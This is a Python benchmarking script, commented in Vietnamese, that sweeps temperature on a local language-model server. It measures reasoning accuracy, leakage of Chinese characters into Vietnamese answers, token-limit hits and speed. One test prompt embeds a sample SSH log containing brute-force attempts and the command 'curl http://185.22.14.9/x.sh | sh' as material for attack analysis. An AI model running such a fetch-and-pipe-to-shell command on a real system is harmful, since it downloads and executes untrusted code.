"""Quét temperature 0.1 -> 1.0 trên Strata hằng ngày (cổng 8087, không đổi cấu hình: temperature gửi trong từng request,
top_p 0.95 / top_k 20 giữ mặc định của cấu hình). Mỗi mức:
  * L2: 20 đề suy luận (reasoning_hard, seeds 7,8 — cùng bộ đã dùng cho 0.6–1.0 ngày 07/12), mức nghĩ high, max 32768 token
  * VN: 16 câu tiếng Việt viết dài (kiểu việc hằng ngày), mức nghĩ high, max 8192 token
Đếm chữ Hán / dấu câu CJK trong phần trả lời và phần suy nghĩ, số lần chạm giới hạn token (lặp vòng), tốc độ.
Chạy lại thì bỏ qua phần đã có.   python -X utf8 temp_sweep.py <thư mục kết quả> [url]
"""
import json, re, statistics, sys, time
from pathlib import Path
HERE = Path(__file__).resolve().parent
TEXT = HERE.parents[1] / "text"
sys.path[:0] = [str(HERE), str(TEXT), str(TEXT / "quality")]
from rt_common import call
import reasoning_hard as rh

OUT = Path(sys.argv[1]); OUT.mkdir(parents=True, exist_ok=True)
URL = sys.argv[2] if len(sys.argv) > 2 else "http://127.0.0.1:8087"
ROWS = OUT / "rows.jsonl"
SRV = HERE.parents[1] / "serve-daily.out"   # log server hằng ngày: đếm "repeated reasoning detected" (server tự nâng temperature lên 1.0 để thoát lặp)
def recov():
    try: return SRV.read_text(encoding="utf-8", errors="replace").count("repeated reasoning detected")
    except OSError: return 0
TEMPS = [0.1, 0.2, 0.3, 0.4, 0.5, 0.6, 0.7, 0.8, 0.9, 1.0]
CJK = re.compile(r"[\u3000-\u303f\u3040-\u30ff\u3400-\u4dbf\u4e00-\u9fff\uf900-\ufaff\uff00-\uffef\uac00-\ud7af]")

rh.SEEDS = [7, 8]
L2 = [(t["id"], t["prompt"], t) for t in rh.build_tasks(2)]
VN = [
    "Giải thích chi tiết cách hoạt động của bộ nhớ đệm (cache) L1, L2, L3 trong CPU, và vì sao truy cập RAM chậm hơn nhiều lần.",
    "Mình đang sửa file dữ liệu của một game quản lý bóng đá: đổi tên giải đấu và sân vận động sang tiếng Việt. Hãy viết hướng dẫn từng bước, các lỗi hay gặp khi file sửa không được game nạp và cách kiểm tra.",
    "Phân tích đoạn log sau và cho biết có dấu hiệu tấn công không, giải thích lý do:\n"
    "Dec 10 03:12:01 sshd[2211]: Failed password for root from 185.22.14.9 port 51022\n"
    "Dec 10 03:12:03 sshd[2213]: Failed password for root from 185.22.14.9 port 51040\n"
    "Dec 10 03:12:05 sshd[2215]: Failed password for admin from 185.22.14.9 port 51061\n"
    "Dec 10 03:14:40 sshd[2290]: Accepted password for deploy from 185.22.14.9 port 52011\n"
    "Dec 10 03:14:52 sudo: deploy : COMMAND=/bin/bash -c 'curl http://185.22.14.9/x.sh | sh'",
    "So sánh ưu nhược điểm của PostgreSQL và MongoDB cho một ứng dụng quản lý đơn hàng vừa và nhỏ. Kết luận nên chọn cái nào và vì sao.",
    "Viết một bài giải thích dễ hiểu cho người mới về việc lượng tử hóa (quantization) mô hình ngôn ngữ: tại sao làm được, mất gì, được gì.",
    "Giải thích đoạn code Python sau làm gì, có lỗi tiềm ẩn nào không, và đề xuất cách viết lại cho rõ hơn:\n"
    "```python\ndef merge(a, b):\n    r = {}\n    for k in a: r[k] = a[k]\n    for k in b:\n        if k in r and isinstance(r[k], dict): merge(r[k], b[k])\n        else: r[k] = b[k]\n    return r\n```",
    "Lập kế hoạch học lập trình Python trong 3 tháng cho người đã biết Excel, mỗi tuần có mục tiêu và bài tập cụ thể.",
    "Giải thích sự khác nhau giữa mã hóa đối xứng và bất đối xứng, cách HTTPS kết hợp cả hai, và vai trò của chứng chỉ số.",
    "Một công ty nhỏ 20 nhân viên muốn sao lưu dữ liệu an toàn. Hãy đề xuất phương án theo quy tắc 3-2-1, ước lượng chi phí và các rủi ro cần lưu ý.",
    "Viết email trang trọng bằng tiếng Việt gửi đối tác để xin lùi thời hạn bàn giao dự án thêm hai tuần, nêu lý do và cam kết.",
    "Giải thích vì sao mô hình MoE (mixture of experts) có tổng tham số lớn nhưng chạy nhanh, và hạn chế của nó khi chạy trên máy có ít VRAM.",
    "Phân tích nguyên nhân có thể khiến máy tính Windows khởi động chậm sau khi cập nhật, và các bước chẩn đoán theo thứ tự.",
    "Tóm tắt các nguyên tắc thiết kế API REST tốt: đặt tên tài nguyên, mã trạng thái HTTP, phân trang, phiên bản, xử lý lỗi. Có ví dụ.",
    "Hãy giải thích khái niệm prompt injection, các dạng tấn công thường gặp với ứng dụng dùng LLM và các lớp phòng thủ.",
    "Kể lại ngắn gọn lịch sử phát triển của Internet từ ARPANET đến nay, nêu các mốc quan trọng.",
    "Một bảng tính có 50.000 dòng đơn hàng. Hãy hướng dẫn dùng Python pandas để lọc đơn lỗi, gộp theo khách hàng và xuất báo cáo, có code mẫu và giải thích.",
]


def done():
    if not ROWS.exists(): return set()
    return {(r["temp"], r["suite"], r["id"]) for r in map(json.loads, filter(str.strip, ROWS.read_text(encoding="utf-8").splitlines()))}


def run():
    have = done()
    for T in TEMPS:
        jobs = [("l2", tid, p, t, 32768) for tid, p, t in L2] + [("vn", f"vn{i:02d}", p, None, 8192) for i, p in enumerate(VN)]
        for suite, tid, prompt, task, mx in jobs:
            if (T, suite, tid) in have: continue
            n0 = recov()
            r = call(URL, [{"role": "user", "content": prompt}], effort="high", max_tokens=mx, timeout=3600, extra={"temperature": T})
            ok = None
            if suite == "l2":
                g = rh.grade(task, r["content"]) if r["status"] == "ok" else False
                ok = bool(g[1] if isinstance(g, tuple) else g)
            row = {"temp": T, "suite": suite, "id": tid, "correct": ok, "status": r["status"], "finish": r["finish"],
                   "cjk_content": len(CJK.findall(r["content"])), "cjk_reasoning": len(CJK.findall(r["reasoning"])),
                   "cjk_sample": "".join(CJK.findall(r["content"]))[:40], "completion_tokens": r["completion_tokens"],
                   "tps": r["tps"], "wall": r["wall"], "t0": r["t0"], "recoveries": recov() - n0}
            with ROWS.open("a", encoding="utf-8") as f: f.write(json.dumps(row, ensure_ascii=False) + "\n")
            print(f"{time.strftime('%H:%M:%S')} T={T} {suite} {tid:<22} {'' if ok is None else ('ĐÚNG' if ok else 'sai ')} "
                  f"CJK {row['cjk_content']}/{row['cjk_reasoning']} · {r['completion_tokens']} tok · {r['tps']} tok/s · {r['finish']} · {r['status']}", flush=True)
        report()


def report():
    rows = [json.loads(l) for l in ROWS.read_text(encoding="utf-8").splitlines() if l.strip()]
    L = ["# Quét temperature 0.1 – 1.0 (Strata hằng ngày, Orca Mix-33G, top_p 0.95, top_k 20, mức nghĩ high)", "",
         "L2 = 20 đề suy luận (cùng bộ đã đo 07/12). VN = 16 câu tiếng Việt viết dài. 'Chữ Hán' = ký tự CJK (Hán, kana, hangul, dấu câu CJK).",
         "'Chạm trần' = hết giới hạn token (thường là lặp vòng). Tốc độ = trung vị tok/s. 'Server cứu lặp' = số lần Strata phát hiện suy nghĩ lặp và tự nâng temperature lên 1.0 để viết tiếp (có sẵn khi dùng hằng ngày).", "",
         "| Temp | L2 đúng | Chữ Hán trong trả lời (L2+VN) | Bài có chữ Hán | Chữ Hán trong suy nghĩ | Chạm trần | Token TB | Tốc độ | Server cứu lặp |",
         "|---|---|---|---|---|---|---|---|---|"]
    for T in TEMPS:
        rs = [r for r in rows if r["temp"] == T]
        if not rs: continue
        l2 = [r for r in rs if r["suite"] == "l2"]
        tps = [r["tps"] for r in rs if r["tps"]]
        L.append(f"| {T} | {sum(1 for r in l2 if r['correct'])}/{len(l2)} | {sum(r['cjk_content'] for r in rs)} | "
                 f"{sum(1 for r in rs if r['cjk_content'])}/{len(rs)} | {sum(r['cjk_reasoning'] for r in rs)} | "
                 f"{sum(1 for r in rs if r['finish'] == 'length')} | {round(statistics.mean(r['completion_tokens'] or 0 for r in rs))} | "
                 f"{round(statistics.median(tps), 1) if tps else '—'} | {sum(r.get('recoveries', 0) for r in rs)} |")
    ex = [f"- T={r['temp']} {r['suite']} {r['id']}: `{r['cjk_sample']}`" for r in rows if r["cjk_content"]]
    if ex: L += ["", "Chữ Hán lọt vào phần trả lời:", ""] + ex[:60]
    (OUT / "REPORT.md").write_text("\n".join(L) + "\n", encoding="utf-8")


if __name__ == "__main__":
    if len(sys.argv) > 2 and sys.argv[2] == "--report": URL = None; report(); sys.exit()
    run(); report(); print("TEMP_SWEEP_DONE")
